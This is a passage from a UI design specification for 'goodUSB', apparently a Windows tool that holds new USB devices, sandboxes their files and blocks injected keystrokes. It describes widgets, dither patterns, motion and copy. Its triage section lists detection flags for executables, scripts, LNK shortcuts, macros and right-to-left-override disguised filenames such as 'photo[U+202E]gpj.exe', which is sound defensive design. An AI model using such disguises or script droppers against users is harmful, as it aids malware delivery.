  | Allow always | Trust VID:PID + serial + descriptor hash. A future arrival with a different descriptor hash is held again with reason "Descriptors changed since trusted" | always |
- Recommendation rule: the most restrictive action that still delivers the device's apparent purpose (storage only → read-only storage; storage + HID → read-only storage; NIC → keep blocked; plain keyboard/mouse → Allow once, which needs the hold).
- **Hold-to-confirm** is required for Allow once / Allow always whenever the device exposes a keyboard or pointer interface. A BadUSB can also be a mouse that clicks. Rules: pointer press must start inside the button at least 500 ms after the bar appeared (defeats pre-positioned clicks); hold 3.0 s; leaving the rect or releasing early cancels and drains (M6); keyboard: Space held 3 s on the focused button. Held devices are driverless, so the keyboard is the user's own.
- Held devices never auto-allow. No timeout.

### 8.15 Sandbox / file triage (Files tab)
- Toolbar (inspector y 212, h 32, x 24..936): segmented filter [All 14][Flagged 8][Executable 4][Safe 4] · spacer · [Discard image] ghost sm in verm · [Scan with Defender] secondary sm (shield glyph) · [Extract n safe files…] primary sm (arrowout glyph; disabled with count 0).
- Table (x 24, y 256, w 600): header 28 (lb.micro t3: Name, Flags, Type by magic, Size) then rows 28 with columns 28 / 22 / 200 / 188 / 92 / 70: checkbox · risk swatch 12×12 (danger B4 k14 verm, caution B4 k8 amber, info D2 hatch t3, safe B4 k4 mint) · name mono.file (control characters rendered as verm key tokens, e.g. `photo[U+202E]gpj.exe`; full path in tooltip) · flags · type by magic ui.micro t2 · size mono.small t2 right-aligned. Row separator D3 dotted `rule`. Selected row `selected`. Sort by any column; default order danger → caution → info → safe, then name.
- Flags (lb.caps 10/12, 1 DIP border in colour, h 16, pad 0 4): danger verm: `EXEC` (PE/ELF/Mach-O by magic), `AUTORUN`, `LNK`, `RTLO` (U+202E or other bidi controls in name), `SCRIPT` (.vbs .js .ps1 .bat .cmd .hta .wsf); caution amber: `DOUBLE EXT`, `MISMATCH` (extension ≠ magic), `HIDDEN`, `MACRO` (OOXML with vbaProject, OLE with macros); info t3 (rule-strong border): `SYSTEM`. Show at most 3, then "+n".
- Checkbox: only safe types are selectable (images, PDF without JS/launch actions, plain text, Office without macros); others show the disabled hatch checkbox with tooltip "Executables and scripts are never extracted."
- Details pane (x 648, y 256, w 288, 1 DIP left rule, pad-left 24): "FILE" px ×2 · name mono 13/18 (risky extension in verm) · badge · ui.strong title ("Shortcut disguised as a PDF") · reasons · sections (lb.micro labels): "Target · parsed, never run" (LNK target/args), "Magic bytes" (first 10 bytes + meaning), "SHA-256" (4 groups of 16 hex per line), "Size · modified · Defender". [Copy SHA-256] secondary sm.
- Footer note (y 696): lock glyph + "Extract copies only images, PDF, text and macro-free Office files to D:\goodUSB\extracted\" ui.small t3.
- Extract flow: folder picker (default `<log folder>\extracted\<device> <date>`), copies written by the sandbox through the service, each copy re-hashed and shown in a result toast. Scan with Defender: runs `MpCmdRun -Scan -ScanType 3 -File <image or extracted copies>`; results fill a "Defender" column (not scanned / clean / threat name in verm). Discard image deletes the sandbox's copy (hold not required; confirm popover "Discard the 14.9 GiB image? The drive itself is untouched.").

### 8.16 Keystroke capture strip
- Dock: height 44, `ground`, 1 DIP rule, padding 0 10; mono.capture t1. Takeover: height 56, `#080504`, rule `#3A1A13`, mono.capture.xl.
- Decoding: printable characters as text; modifier chords as one key token ("CTRL+A", "WIN+R", "ALT+TAB"); special keys as tokens ("ENTER", "BKSP", "CAPS", "ESC", "TAB"); auto-repeat runs (same vk down without up, < 50 ms apart) collapse to token + "×n" (mono.small t3) and are excluded from cadence; injected keys (LLKHF_INJECTED) get verm token borders. Key token: h18 (22), 1 DIP control border, lb.caps 10 (11) t2, pad 0 4, margin 0 3.
- Overflow: the newest key stays visible at the right edge (right-aligned once the content is wider than the strip); the left 64 (72) DIP get the D7 fade mask. When it fits, it is left-aligned.
- Live cursor: block 9×18 (11×24) in the state ink, D16 blink while capture is live; removed when the hold ends.
- [Decoded | Raw] toggle (dock header, ghost): Raw lists `vk scan ↓/↑ Δms injected` rows in mono.small.
- Below: cadence ticks (14 tall): dotted baseline (1 px every 4 DIP, `rule`), one 1-DIP tick per key-down at its time offset across the hold window (takeover: last 1.0 s). Human typing scatters; machine typing collapses into a solid bar. Stats line mono.small t2: "26 keys · human · median 121 ms · 1 repeat run" / "3 keys · no typing rule fired · held, not delivered" / "R1 faster than a human · 4 ms ±0.4" (verdict words in mint/amber/verm; rules always as `R# plain name`). Unlock-code digits are consumed by the matcher and never appear in the capture or feed the rules.

### 8.17 Dock (activity)
- Expanded 192: left Timeline (575), right keystrokes (384, 1 DIP left rule).
- Header 40: px ×2 title t2 ("TIMELINE", "LAST HOLD" t2, "THIS HOLD" amber when live) + meta mono.small t3 + right actions (ghost sm "Log folder", Raw toggle).
- Timeline row 28: time mono.small t3 w 84 ("13:11:44.6") · glyph 12 (arrowin arrival, arrowout removal, lock held / Windows locked, check clean/allowed, warn, danger, keycap key, volume, disk, chip interfaces) · title ui.small t1 w 196 (key part semibold) · detail mono.small t2 ellipsis. Rule events: title "**Windows locked** · rule R2", detail "machine-regular rhythm · trusted keyboard Logitech USB Receiver · 38 keys ±1.1 ms" (verm lock glyph); "Keyboard trusted by code" (mint check); "Unlock code cleared (Esc)" / "Code digit rejected: 12 ms after previous" (t2). Newest first; newest row `raised` for 3 s after arrival. Click selects the device and the relevant tab.
- Collapsed 32: "TIMELINE" px ×2 + last event mono.small t3 + "Expand" ghost sm (chevu glyph).

### 8.18 Buttons
| Variant | Rest | Hover | Pressed | Disabled |
|---|---|---|---|---|
| Primary | bg t1, label `ground` | bg t1-hi | bg t1-lo | bg raised, label t-dis |
| Secondary | 1 DIP control border, label t1 | bg raised | bg selected | border rule, label t-dis |
| Ghost | label t2 | label t1, bg raised | bg selected | label t-dis |
| Ghost danger | label verm | bg raised | bg selected | label t-dis |
| Hold (D13) | 1 DIP border verm (keyboard-enabling) or t1; label + "HOLD 3 S" tag on a solid plate of the surface colour | border 2 DIP | fill runs | label t-dis, hatch border |
Sizes: default h32 pad 0 14 lb.button 13; sm h28 pad 0 10 12; big h40 pad 0 18. Optional leading 12 glyph, 8 gap. Focus ring 2 DIP t1, offset 2, all variants. Hold completion: button flips to solid ink with `on-ink` label for 120 ms, then the action runs.

### 8.19 Toggles, checkboxes, steppers, inputs
- Toggle 36×18: on = state ink fill (mint unless acting), thumb 12×12 `on-ink` at (21,3); off = 1 DIP control border, thumb control at (2,2); unavailable = rule-strong border, thumb D2 hatch t-dis. Thumb slides 120 ms (M9). Label is the row text; accessible name required.
- Checkbox 14×14: off 1 DIP control; on = t1 fill + check glyph `ground`; unavailable = rule-strong border + hatch. Space toggles.
- Numeric stepper (settings): 132×32: [−] 32 | value 68 (mono 13 t1 centred + unit t3: "15 s") | [+] 32, 1 DIP control border, inner dividers rule-strong. ↑/↓ ±1, PgUp/PgDn ±10, wheel ±1, typing allowed. Invalid: border verm + helper ui.small verm below ("5 to 120 seconds"). Ranges: settle 5–120 s (default 15); lock Windows after 60–900 s (default 180, shown as m:ss).
- Text / path input: h32, bg raised, 1 DIP control border, mono.value t1, placeholder t3; focus border t1 (no ring). Path inputs pair with [Browse…] secondary sm and [Open] ghost sm.
- Segmented filter: h22, 1 DIP rule-strong; items lb.caps 11 t3 + counts mono 11 t3; selected bg raised + t1.

### 8.20 Toast
Width 360, `panel`, 1 DIP rule-strong, D9 shadow. Band 6 DIP at top: B4 in the state ink on the state field; for auto-dismissing toasts coverage = remaining time (k 16→0 over 8 s, updated every 0.5 s; hover pauses), for sticky toasts solid k16. Title ui.toast with 12 glyph (8 gap); body ui.small 12/18 t2 indented 20; actions ghost sm (first one t1).
Kinds: **Looks clean** (mint, 8 s): "VendorC ProductCode is mounted read-only as E:. Your keyboard is back; 26 keys typed during the hold were held, not delivered." [Show keys] [Dismiss] · **Warning** (amber, sticky): new mouse / network / serial / CD-ROM interface ("The USB also registered as a network adapter. These can redirect traffic. [Show device] [Dismiss]") · **Blocked activity** (verm, sticky): "Keyboard released: the device was unplugged. 47 keystrokes were blocked. Keep it away until it has been analysed." · **Windows was locked** (verm, sticky, shown after sign-in): "Windows was locked at 13:45:07: USB Composite Device was still attached after 3:00." or "…: trusted keyboard Logitech USB Receiver tripped R2 machine-regular rhythm." [Show timeline] · **Held** (amber, sticky, when window hidden): "Flash Disk is held with no drivers. [Review]" · **Shield off** (ash): "Protection is off. [Turn on]".
Placement: in-app bottom-right of the inspector (right 24, bottom 16 above the dock). When the main window is hidden or minimised, the toast is its own always-on-top borderless viewport at the bottom-right of the primary monitor's work area (16 margin). Max 3 stacked, 8 gap, newest on top.

### 8.21 LOCKED takeover window
- One borderless, always-on-top, no-taskbar viewport per monitor (or at least the monitor with the cursor), covering the full monitor. Background: D6 scrim (opaque `scrim` pixels at B4 k12, holes transparent so the desktop shows through 1/4 of pixels). If per-pixel transparency is unavailable, fall back to an opaque `#050504` fill.
- Panel 1040×672 centred, `#110A08`, 2 DIP verm border. Panel-relative coordinates:
  - Hazard band (0,0,w,44): D12, with solid verm plates (h28, top 8): left "POSSIBLE BADUSB ATTACK" px ×2 on-ink at x 24; right "13:42:07 · NEW KEYBOARD" mono 12 on-ink at right 24.
  - Left column x 40, w 560: "UNPLUG" (y 84) / "IT NOW" (y 180) px ×12 verm with D8 shadow; lead (y 288, w 540) ui.lead t1: "A device just announced itself as a **keyboard**. goodUSB is blocking every keystroke and recording what it tries to type. Your keyboard comes back by itself once the device is removed."; device line (y 368): plate 44 `#21110D` + keyboard glyph ×3 verm, name ui.toast, mono line "16D0:0753 · matches Digispark · Port 2", DANGER badge; reasons line (y 424): danger glyph + mono.small t2 "new keyboard 03/01/01 · Digispark 16D0:0753 · **R1 faster than a human**" (rule in verm).
  - Right column x 640, w 360:
    - Lock countdown: "KEYBOARD LOCKED" lb.micro t2 + lock glyph (y 84); px ×8 verm countdown with D8 shadow + "until Windows locks" lb 12 t2; D4 bar 360×10 (B8, track `#2A1510`, k = 64 × remaining / cap); ui.small t2 (2 lines): "Released when the device is unplugged, or when you type the code. If it is still plugged in after 3:00, Windows locks."
    - **Unlock code** (from y ≈ 330): "IS THIS YOUR KEYBOARD?" lb.micro t2 + keycap glyph; the 6-digit code px ×6 grouped 3+3 with one space ("482 917", 234 DIP wide): digits already typed are solid t1, digits still to type are drawn through B4 k8 in t3 (D19), so the code fills in as it is typed; "2 of 6" mono.small t3 beside it; ui.small t2: "Type **482 917** on it to trust it. No focus needed. Esc clears."
  - Capture (x 40, y 470, w 960): label row (keycap glyph, "CAPTURED, NOT DELIVERED · 47 keys", right "decoding live · R1 faster than a human · 4 ms ±0.4"); strip 56; cadence ticks over the last 1.0 s with axis labels "−1.0 s … now" and "47 key-downs in 0.19 s · people type 80–250 ms apart".
  - Footer 68 (1 DIP `#3A1A13` top rule): "**Ctrl + Alt + Del always works.** The mouse is not blocked." · [Mute alarm] secondary big. **No release button.** Nothing on the takeover can unlock the keyboard with the mouse.
- Unlock code rules (UI side): 6 random digits, new code per lock episode, never logged in clear. The hook matches digits itself from the *new* keyboard's key-downs (no focus needed; top-row digits and numpad both count). A digit arriving < 30 ms after the previous one is rejected as machine input: the slot it would fill flashes verm (D18, 120 ms), the counter shows "machine input rejected", and the attempt resets. Esc clears typed digits. A wrong digit clears the attempt and shakes nothing (no motion); after 3 wrong attempts the code is replaced with a new one (D17 dissolve, 240 ms). Code accepted → the device becomes a trusted keyboard (typing rules still apply).
- Exit states (panel content swaps with D17, 1.5 s, then the scrim dissolves out, M11): unplugged → "UNPLUGGED" px ×8 mint + "Your keyboard is back. 47 keystrokes were blocked." · code accepted → "TRUSTED" px ×8 mint + "Keys from this keyboard pass from now on. Typing rules still watch it." · cap reached → the takeover stays while Windows locks; after sign-in it returns with a new code if the device is still attached, and a "Windows was locked" toast is queued.
- Interaction: the keyboard is blocked globally by our own hook, so apart from the code digits and Esc the takeover is mouse-only and nothing reacts to other keys. Mute alarm is the only mouse action that changes anything.
- Sound: alarm (Section 11) until muted, unplugged or trusted.

### 8.22 Tray icon and menu
- Icon: shield glyph (Appendix A.2) drawn in the state ink with a 1 px `#000000` outline (legible on light and dark taskbars). Fill level by state: OFF outline only + ash · ARMED fk1 mint · HOLDING/HELD fk2 amber · LOCKED fk4 verm. Raster sizes: 16 (art ×1 + 2 px padding), 20 (×1 + 4), 24 (×2), 32 (×2 + 4). No animation (Windows tray animation costs CPU and distracts); state changes swap the icon.
- Tooltip: "goodUSB · Armed · 4 layers" / "goodUSB · Holding keyboard · 11 s" / "goodUSB · 1 device held" / "goodUSB · Keyboard locked".
- Left click: show and focus the main window. Right click: native menu (muda; not custom-styled):
  ```
  goodUSB · Armed · 4 layers            (disabled header)
  ──────────
  Open goodUSB
  Protection on                         ✓
  Release keyboard now                  (only while HOLDING; never shown while LOCKED)
  Review held device…                   (only while HELD; "Review 2 held devices…")
  ──────────
  Layers ▸  Keyboard shield ✓ · Quarantine gate ✓ · Sandbox reader ✓ · Storage hardening ✓
  Open log folder
  Settings…
  ──────────
  Quit goodUSB
  ```
  Quit while a device is HELD or the keyboard is held asks for confirmation in a native dialog.

### 8.23 Settings view
Opened by the title-bar sliders button (Ctrl+,). Replaces inspector + dock; rail stays. Header 64: "SETTINGS" px ×3 t1 at (24,24), [Back] ghost (Esc). Single column x 24, w 640, scroll. Sections (px ×2 titles, 20 gap), rows 56: label ui.body t1 + description ui.small t3 on the left, control right-aligned at x 664.
- PROTECTION LAYERS: the four layers with toggles, admin tags and status (same data as the rail, with longer descriptions).
- KEYBOARD SHIELD: Settle window [stepper 15 s, 5–120] · Lock Windows after [stepper 3:00, 1:00–15:00] ("If a new keyboard is still plugged in after this, Windows locks.") · Typing rules: R1 faster than a human [toggle] · R2 machine-regular rhythm [toggle] · R3 keys released faster than a finger [toggle] (thresholds shown read-only from the engine) · Lock Windows when a trusted keyboard trips a rule [toggle, on] · Show takeover on all monitors [toggle].
- QUARANTINE GATE: Trusted devices (list with revoke) · Blocked devices (list) · Hold devices that were present before arming [toggle, off].
- SANDBOX READER: Backend [segmented: WSL2 VM | Built-in parser] · Extract folder [path].
- STORAGE HARDENING: AutoRun and AutoPlay off · Deny execute from removable storage · Removable storage read-only (three toggles, each ADMIN).
- STARTUP: Start with Windows · Start with protection on.
- LOGGING: Log folder [path + Browse + Open] · Keep logs for [stepper 30 days].
- SOUNDS: Alarm on new keyboard · Warning blips · Clean blip.
- SERVICE: status row (swatch + word + version), [Install…] / [Start] / [Repair] / [Uninstall].

### 8.24 Empty, error and first-run states
- Inspector, nothing selected: centred shield glyph ×8 drawn with fk1 grain fill, "Select a device" ui.title, "Or plug one in. It will be held and inspected here first." ui.body t2.
- New-since-armed group empty: one 40 DIP row "Nothing new since 09:02." ui.small t3.
- Timeline empty: "No events yet. Arrivals, holds, decisions and keystrokes land here."
- Capture after a clean hold: "Nothing typed during the hold." in mint ui.small.
- Sandbox: parser failure → banner turns amber "SANDBOX · COULD NOT READ" + reason ("Unsupported filesystem: exFAT with encryption") + [Keep blocked] / [Discard image].
- Self-test (footer): runs only while the user is active (an injected test key would reset the idle timer and defeat auto-lock). Copy: "Self-test passed 2 min ago" (mint check, relative time updates per minute) · "Self-test waits until you're back" (t3, while idle) · failed: verm cross + "Self-test failed: keyboard hook is not intercepting. Keyboard Shield is not protecting you." + [Retry]; Keyboard Shield row acting in verm.
- Service stopped: layers header "SERVICE STOPPED" amber + Quarantine/Sandbox/Hardening rows unavailable with "service stopped · Start".
- WSL2 missing: Sandbox row "built-in parser · WSL2 not found".

### 8.25 Service setup sheet (first run / "Install…")
Inspector content replaced by a sheet: "PRIVILEGED SERVICE" px ×3; what it enables (Quarantine gate, Sandbox reader, Storage hardening) as three rows with glyphs; what it does on the machine (installs a Windows service and a device filter; writes policy keys only when you turn on hardening; can be removed from Settings); [Install (asks for admin)] primary → UAC → progress as a D4 dissolve bar filling (B8 0→64) with step text → result (mint "Service running" or verm error + [Copy details]). [Not now] ghost keeps Keyboard Shield-only mode, which is fully functional.

---

## 9. Dither system

### 9.1 Definitions
- Bayer matrices (recursive `M2n = [[4M, 4M+2], [4M+3, 4M+1]]`):
  - B2 = `[[0,2],[3,1]]`
  - B4 = `[[0,8,2,10],[12,4,14,6],[3,11,1,9],[15,7,13,5]]`
  - B8 = standard 8×8 from the recursion (values 0..63).
- Lit rule: cell (cx, cy) is lit iff `M[cy mod n][cx mod n] < k`, with level k ∈ 0..n² (so "B4 k4" = 4/16 coverage, "B8 k40" = 40/64).
- Cell size: a pattern cell is `c = max(1, round(cell_dip × ppp))` physical pixels (cell_dip 1 for fine patterns, 2 for grain/hazard).
- Anchoring: cell coordinates are computed from the **window client origin in physical pixels** (`cx = floor(px / c)`), never from the element. Adjacent patterns therefore line up with no seams, and patterns don't swim when panels move.
- Colour: patterns are alpha masks (white = lit) tinted at draw time; unlit pixels show whatever was drawn underneath (usually the solid field colour).
- Hatch (D2): `(cx + cy) mod 4 == 0`, cell 1 px, a 1 px diagonal every 4 px. Means "off / not applicable / baseline / unavailable".

### 9.2 The coverage ladder (meaning)

| Coverage | Meaning | Where |
|---|---|---|
| hatch | inactive, n/a, baseline, unavailable | OFF, BASELINE, disabled layers, unsafe checkboxes |
| 1/16 | watching | status grain |
| 3/16 | unknown yet | skeletons |
| 4/16 | clean | CLEAN swatches, safe files |
| 8/16 | caution / held / settling | CAUTION, HELD swatches, layer-on swatches, glyph shadows |
| 12/16 | blocked view | takeover scrim |
| 14/16 to solid | danger | DANGER swatches, danger files, LOCKED rule |
| k/64 decreasing | time remaining | dissolve bars, toast band |
| k/64 increasing | commitment | hold-to-confirm fill |

### 9.3 Pattern catalogue

| ID | Pattern | Matrix · level · cell | Colours | Size / where | Animation |
|---|---|---|---|---|---|
| D1 | Risk swatch | B4 · CLEAN k4, CAUTION/HELD k8, DANGER k6 holes on verm plate (files: k14 verm), SETTLING k2..14 · cell 1 | ink on transparent | 10×10 badges, 12×12 layer/file rows, 24×24 verdict | SETTLING breathes 8 fps |
| D2 | Hatch | (cx+cy) mod 4 == 0 · cell 1 | t3 / ash-dim / t-dis / rule-strong | baseline badges, unavailable toggles/rows, unsafe checkboxes, OFF grain, OFF rule | none |
| D3 | Dotted rule | B2 k2 · cell 1 | state ink (title rule, banner top), t2 (tab hover), rule-strong (leaders), rule (KV/file separators) | 2 DIP title-bar rule, 2 DIP banner rule, 1 DIP lines | HOLDING title rule marches +1 cell per step at 6 fps; LOCKED uses k4 (solid) |
| D4 | Dissolve bar | B8 · k = round(64 × remaining / total) · cell 1 | ink over `raised` (takeover track `#2A1510`; row progress over amber-dim) | 280×8 status, 2 DIP row progress, 360×10 takeover (time to Windows lock), service install progress | redraw only when k changes (15 s hold: about 4 Hz; 180 s cap: every 2.8 s) |
| D4b | Toast band | B4 · k 16→0 · cell 1 | ink on field | 6 DIP band | step every 0.5 s |
| D5 | Skeleton | B4 k3 · cell 1 | t3 over raised | 8 DIP tall bars, 96–180 wide | breathes k2..4 at 6 fps while visible |
| D6 | Scrim | B4 k12 · cell 1 | `scrim`, holes transparent | full monitor behind the takeover | dissolve in 0→12 over 200 ms, out 12→0 over 200 ms |
| D7 | Fade mask | horizontal ramp, B4, k = round(16 × (1 − x/L)) · cell 1 | colour of the strip background | left 64 DIP of the dock strip, 72 of the takeover strip | none |
| D8 | Glyph shadow | B4 k8 · cell 1, offset +1 glyph px x and y | state dim | px.state, px.count, px.alarm | none |
| D9 | Dither shadow | B4 · k = round(10 × (1 − d/12)) for d = 0..12 DIP outside the rect (Chebyshev) · offset (0, +4) · cell 1 | `shadow` | toasts, popovers, menus, tooltips | none |
| D10 | Status grain | B4 k1 · cell 2 | state dim over state field | top 62 DIP of the calm status block only | none (see D11) |
| D11 | Sweep | D10 with a band 80 DIP wide whose level rises to k6 at its centre (triangle) | state dim | calm status block, ARMED only | one-shot, 3.2 s at 8 fps, on: arming, window shown from tray, pointer entering the status block. Never loops |
| D12 | Hazard band | 45° bands 8 cells wide (cell 2 DIP): solid verm (k16) alternating with B4 k5 verm on `#2A120C` | verm | 44 DIP band across the takeover | crawl +1 cell per frame at 8 fps while the takeover is visible |
| D13 | Hold fill | B8 · k 0→64 over 3000 ms · cell 1 | verm (keyboard/pointer-enabling) or t1 | inside hold buttons; label on a solid plate | about 21 Hz while pressed, drain 300 ms |
| D14 | Wordmark | "GOOD" glyph pixels through B2 k2 (cell 1 px), "USB" solid | t1 | title bar | none |
| D15 | Pending glyph | 12×12 box, interior through B4 k3..13 | amber | pending reasons | breathes 8 fps while visible |
| D16 | Capture cursor | B4 k16 ↔ k8 | state ink | 9×18 / 11×24 | 2 Hz while capture is live |
| D17 | State dissolve | B8 overlay of the new field colour, k 0→64 in 8 steps | new state field + ink | status block, title rule, banner on state change | one-shot 240 ms; text swaps at step 4 |
| D19 | Code fill | untyped code digits: glyph pixels through B4 k8 in t3; typed digits: solid t1 | t3 / t1 | takeover unlock code (px ×6) | per digit, instant; rejected digit flashes verm 120 ms |
| D18 | Reveal | overlay of the surface colour through B4 k16→0 (enter) / 0→16 (exit) | surface colour | new rows, toasts, popovers, tab content | enter 160 ms (5 frames), exit 120 ms (4 frames) |

---

## 10. Motion

Principles: motion means **state change** or **time passing**, nothing else. Transitions are dissolves (threshold order), not fades or slides; geometry moves only for toggles and the dock. Idle must cost nothing.

| ID | Trigger | What | Pattern | Rate | Duration | Kind |
|---|---|---|---|---|---|---|
| M1 | global state change | status block field + word, title rule, tray icon | D17 | 30 fps | 240 ms | one-shot |
| M2 | row/toast/popover/tab content appears or leaves | reveal | D18 | 30 fps | 160 / 120 ms | one-shot |
| M3 | HOLDING | countdown digits 1 Hz; D4 bar and row progress on level change; title rule march 6 fps; SETTLING swatch, pending glyphs and skeletons breathe 8/8/6 fps while on screen | D3 D4 D5 D15 D1 | ≤ 8 fps | settle window | continuous **only while HOLDING** |
| M4 | LOCKED | takeover hazard crawl 8 fps; countdown to Windows lock 1 Hz; D4 on level change (180 s cap: every 2.8 s); cursor 2 Hz; code digit fills instantly on arrival | D12 D4 D16 D19 | ≤ 8 fps | until unplugged, trusted or locked | continuous **only while LOCKED** |
| M5 | ARMED | static. Sweep D11 only on arm / show / hover | D11 | 8 fps | 3.2 s | one-shot |
| M6 | hold button | fill grows on level change; release early drains 64→0 | D13 | ~21 Hz | 3 s / 300 ms | while pressed |
| M7 | toast auto-dismiss | band empties | D4b | 2 Hz | 8 s | one-shot |
| M8 | key captured | token appears instantly; strip shifts left with no animation | none | event | none | event |
| M9 | toggle / master switch | thumb slides; track fill reveals | egui `animate_value_with_time` + D18 | display rate | 120 ms ease-out | one-shot |
| M10 | dock collapse/expand | height | `animate_value_with_time` | display rate | 160 ms ease-out | one-shot |
| M11 | takeover in / out | scrim dissolve; panel appears instantly (urgency); out: "KEYBOARD BACK" 1.5 s then scrim dissolves | D6 | 30 fps | 200 ms | one-shot |

Easing for geometric motion: ease-out exponential/cubic equivalent to `cubic-bezier(0.2, 0, 0, 1)`. Dissolves are linear in k (ordered dithering is already perceptually even).

Reduced motion (Windows "Animation effects" off, `SPI_GETCLIENTAREAANIMATION` = false, or app setting): no sweeps, marches, breathing, crawls or blinking (use mid levels: swatch k8, skeleton k3, cursor solid). Transitions are instant swaps. Countdown bars still update (they are information), at most 1 Hz. Nothing flashes faster than 3 Hz in any mode.

**Idle budget:** ARMED with no hover = **zero scheduled repaints** except one repaint per minute while the window is visible (relative times). Hidden window = repaint only on backend events.

---

## 11. Sound (1-bit audio, synthesised, no assets)

Square waves, generated in code; follow the system volume; each toggleable in Settings.
- Alarm (LOCKED): alternating 880 Hz / 660 Hz, 150 ms each, 6 tones, repeated every 4 s until muted, unplugged or trusted by code.
- Warning (HELD, risky interface): two 1000 Hz blips, 60 ms, 60 ms gap.
- Clean: one 1300 Hz blip, 40 ms, −12 dB.

---

## 12. Accessibility

- Contrast: Section 3.3. All text ≥ 4.5:1, control boundaries ≥ 3:1.
- Never colour alone: every state has a word (badge label, state word, gate text) **and** a coverage pattern (swatch density, hatch). Risky chips/flags also carry words.
- Keyboard map:
  - Tab / Shift+Tab: title buttons → master switch → layer toggles → device filter → device list → inspector tabs → inspector content → decide bar → dock.
  - Device list ↑ ↓ Home End PgUp PgDn; Enter focuses inspector. Ctrl+Tab / Ctrl+Shift+Tab cycles inspector tabs. Ctrl+C / Ctrl+Shift+C on KV rows. Space toggles. Space held 3 s on hold buttons. Ctrl+, settings. Ctrl+L log folder. F5 re-read selected device. Esc closes popovers/settings.
  - LOCKED: the keyboard is blocked system-wide (including for goodUSB). The only keys that act are the unlock-code digits and Esc typed **on the new keyboard**, matched by the hook without focus. The mouse can only mute the alarm; it can never unlock. Ctrl+Alt+Del always works (stated on screen).
  - HELD: the keyboard works (held device is driverless); default focus is the recommended action.
- Focus: 2 DIP t1 ring, 2 DIP offset, square, on every focusable custom widget.
- Screen readers: enable eframe's AccessKit. Every custom widget reports role + label + value/state (e.g. `Button "Allow once, hold 3 seconds"`, `Switch "Quarantine gate" on`, badge text included in row labels: "VendorC ProductCode, clean, read-only").
- Minimum text 10 DIP (axis labels only); interactive labels ≥ 11 DIP; body 13.
- DPI 100–200 %: all pixel art and dither scale by integer physical multiples (Section 14.4), vector text scales normally.

---

## 13. Copy

Voice: short, plain, second person, present tense. Say what happened, what is safe, what to do. No "Oops", no exclamation marks except the takeover band. Device names come from their own strings ("VendorC ProductCode"); identifiers in mono. Verbs on buttons name the action ("Allow as read-only storage", not "OK"). Durations: "15 s", "4:52", "0:41". Times: 24 h with seconds in data ("13:11:17.4"), without in prose ("13:11").

Key strings: "Looks clean" · "Held · no drivers loaded" · "Captured, not delivered" · "Nothing typed during the hold." · "Release keyboard now" (HOLDING only) · "Unplug it now" · "Is this your keyboard? Type 482 917 on it to trust it." · "Released when the device is unplugged, or when you type the code. If it is still plugged in after 3:00, Windows locks." · "until Windows locks" · "Self-test passed 2 min ago" · rule names "R1 faster than a human", "R2 machine-regular rhythm", "R3 keys released faster than a finger" · "Ctrl + Alt + Del always works. The mouse is not blocked." · "Metadata only, files never opened" · "Nothing on this drive is opened or executed." · "Exposes a keyboard: full access needs a 3 s hold".

---

## 14. Implementation notes for egui / eframe

### 14.1 Window and viewports
- `NativeOptions.viewport = ViewportBuilder::default().with_title("goodUSB").with_decorations(false).with_inner_size([1280.0, 800.0]).with_min_inner_size([1024.0, 680.0]).with_icon(shield_icon)`. Renderer: glow. `vsync: true`.
- Custom title bar: on a primary-button drag start in the drag region send `ViewportCommand::StartDrag`; double-click toggles `ViewportCommand::Maximized(!maximized)`; min `ViewportCommand::Minimized(true)`; close button and `close_requested()` → `ViewportCommand::CancelClose` + `ViewportCommand::Visible(false)` (hide to tray). Resize: 6 DIP invisible edge/corner zones that send `ViewportCommand::BeginResize(ResizeDirection::…)` on press and set the matching resize cursor on hover. (Windows Snap Layouts flyout is not available on a borderless winit window; accept.)
- Takeover: `ctx.show_viewport_immediate(ViewportId::from_hash_of(("takeover", monitor)), ViewportBuilder::default().with_decorations(false).with_always_on_top().with_taskbar(false).with_transparent(true).with_position(monitor_origin).with_inner_size(monitor_size), …)`; clear colour `[0,0,0,0]` for that viewport so the D6 scrim holes are transparent. Send `ViewportCommand::Focus` and `RequestUserAttention(Critical)`. If transparency fails on the user's GPU/driver, use an opaque fill (Section 8.21). Create it from the root `update`, which still runs when the root window is hidden as long as a repaint is requested by the backend event.
- Toast when hidden: a small immediate viewport, always-on-top, no taskbar, positioned in the work area.
- Tray: `tray-icon` crate + `muda` native menu (8.22). Icons generated from the shield bitmap at 16/20/24/32 at startup (RGBA, 1 px black outline). Tray events arrive on a channel; call `ctx.request_repaint()`.

### 14.2 Fonts
`FontDefinitions`: read bytes at startup with `std::fs::read(r"C:\Windows\Fonts\…")`; insert `segoeui.ttf` → "segoe", `seguisb.ttf` → "segoe-sb", `bahnschrift.ttf` → "bahn", `CascadiaMono.ttf` (fallback `consola.ttf`) → "mono", `seguisym.ttf` → "sym" (optional). Families: `Proportional = [segoe, sym]`, `Monospace = [mono, sym]`, `Name("ui-semibold") = [segoe-sb, segoe, sym]`, `Name("label") = [bahn, segoe, sym]`. If a file is missing, fall back to egui's built-in fonts and log it. Text uses `LayoutJob`/`TextFormat { font_id, color, extra_letter_spacing, line_height: Some(..) }`; one-line labels use `wrap.max_rows = 1`, `break_anywhere = true`, `overflow_character = Some('…')`. egui renders the default instance of variable fonts (Bahnschrift Regular, Cascadia Mono Regular), which is exactly what this spec uses.

### 14.3 Textures (create once at startup; all tiny; all `TextureOptions { magnification: Nearest, minification: Nearest, wrap_mode: Repeat, .. }`)

| Texture | Size (texels) | Content |
|---|---|---|
| `B2[k]` k=0..4 | 2×2 each | lit = white α255, unlit = α0 |
| `B4[k]` k=0..16 | 4×4 each | " |
| `B8[k]` k=0..64 | 8×8 each | " |
| `HATCH` | 4×4 | (x+y) mod 4 == 0 |
| `HAZARD` | 16×16 | band = floor((x+y)/8) mod 2; band 0 = all lit, band 1 = B4 k5 (tinted verm; draw the `#2A120C` fill first) |
| `RAMP_SHADOW_EDGE` | 12×4 | column d lit by B4 at k = round(10 × (1 − d/12)) (rotate/flip uvs for the 4 edges; corners use `RAMP_SHADOW_CORNER` 12×12 with Chebyshev d) |
| `RAMP_FADE` | 72×4 | column x lit by B4 at k = round(16 × (1 − x/72)); draw with uv width = L / cell |

One texel = one pattern cell. Total < 30 KB, uploaded once. Cell size is applied through UVs, so a DPI change needs **no regeneration**.

### 14.4 Snapping dither and pixel art to device pixels
```rust
let ppp = ctx.pixels_per_point();
let snap = |v: f32| (v * ppp).round() / ppp;                 // points -> physical-pixel-aligned points
let cell_px = |cell_dip: f32| (cell_dip * ppp).round().max(1.0);
// Tiled mask over rect r (points), matrix size n (2/4/8), level k:
